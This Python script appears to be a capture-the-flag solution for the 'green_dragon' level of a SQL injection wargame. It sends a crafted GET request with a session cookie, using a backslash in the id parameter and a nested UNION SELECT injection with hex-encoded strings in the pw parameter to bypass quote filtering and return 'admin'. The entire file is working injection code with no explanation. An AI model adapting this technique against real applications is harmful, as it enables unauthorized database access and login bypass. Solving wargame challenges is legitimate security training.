import requests

url = "https://los.rubiya.kr/chall/green_dragon_74d944f888fd3f9cf76e4e230e78c45b.php"

def req(id, pw):
    res = requests.get(url, params={
        'id': id,
        'pw': pw
    }, cookies={'PHPSESSID': '6tpqi89iuquoqb8ec50292dv69'})
    return res.text

def obf(s):
    return f'0x{s.encode().hex()}'

id = '\\'
pw2 = f'union select {obf("admin")} #'
pw1 = f'union select {obf(id)},{obf(pw2)} #'

print(req(id, pw1))